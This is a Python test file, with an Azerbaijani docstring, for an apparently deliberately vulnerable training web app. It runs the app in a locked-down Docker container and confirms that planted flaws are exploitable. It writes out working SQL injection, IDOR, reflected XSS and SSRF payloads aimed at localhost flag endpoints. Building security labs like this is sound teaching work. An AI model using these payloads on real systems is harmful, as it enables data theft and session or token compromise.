"""Qəsdən zəif (real) veb hədəf tətbiqinin izolyasiyalı testləri (SQLi, IDOR, XSS, SSRF)."""

from pathlib import Path
import subprocess

APP_PY = Path(__file__).resolve().parents[2] / "labs" / "vulnerable-apps" / "cyberlab-web-vuln" / "app.py"


def test_real_vulnerable_web_app_isolated_endpoints() -> None:
    cname = "cyberlab-vuln-web-smoke"
    subprocess.run(["docker", "rm", "-f", cname], capture_output=True)
    try:
        subprocess.run(
            [
                "docker", "run", "-d", "--name", cname,
                "--network", "none",
                "--cap-drop", "ALL",
                "--security-opt", "no-new-privileges:true",
                "--pids-limit", "64",
                "--memory", "256m",
                "cyberlab/m20-redteam:latest",
                "sleep", "60",
            ],
            check=True, capture_output=True, text=True,
        )
        src = APP_PY.read_text(encoding="utf-8")
        subprocess.run(
            ["docker", "exec", "-i", cname, "sh", "-c", "cat > /lab/workspace/vuln_app.py"],
            input=src, text=True, check=True,
        )
        probe = r"""
import json, subprocess, time, urllib.parse, urllib.request

proc = subprocess.Popen(["python3", "/lab/workspace/vuln_app.py"], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
try:
    for _ in range(20):
        try:
            if urllib.request.urlopen("http://127.0.0.1:8088/health", timeout=1).status == 200:
                break
        except Exception:
            time.sleep(0.1)

    # 1) SQLi UNION extracts INTERNAL_VAULT secret_note
    sqli_q = urllib.parse.quote("' UNION SELECT id, secret_note FROM products WHERE name='INTERNAL_VAULT'--")
    r_sqli = json.loads(urllib.request.urlopen(f"http://127.0.0.1:8088/search?q={sqli_q}").read().decode())
    assert any("FLAG{real_sqli_sqlite_lab}" in str(row) for row in r_sqli["results"]), r_sqli

    # 2) IDOR reads Bob's note (id=102)
    r_idor = json.loads(urllib.request.urlopen("http://127.0.0.1:8088/api/notes?id=102").read().decode())
    assert r_idor["owner"] == "bob_admin" and "FLAG{real_idor_bola_lab}" in r_idor["body"], r_idor

    # 3) Reflected XSS
    xss_q = urllib.parse.quote("<script>alert(1)</script>")
    r_xss = urllib.request.urlopen(f"http://127.0.0.1:8088/greet?name={xss_q}").read().decode()
    assert "<script>alert(1)</script>" in r_xss, r_xss

    # 4) SSRF internal metadata
    ssrf_q = urllib.parse.quote("http://127.0.0.1:8088/internal/metadata")
    r_ssrf = json.loads(urllib.request.urlopen(f"http://127.0.0.1:8088/fetch?url={ssrf_q}").read().decode())
    assert r_ssrf["proxied"]["iam_token"] == "FLAG{real_ssrf_metadata_lab}", r_ssrf

    print("ALL_VULN_CHECKS_OK")
finally:
    proc.terminate()
    proc.wait(timeout=5)
"""
        r = subprocess.run(["docker", "exec", cname, "python3", "-c", probe], capture_output=True, text=True)
        assert r.returncode == 0, f"Probe failed: {r.stdout} {r.stderr}"
        assert "ALL_VULN_CHECKS_OK" in r.stdout
    finally:
        subprocess.run(["docker", "rm", "-f", cname], capture_output=True)
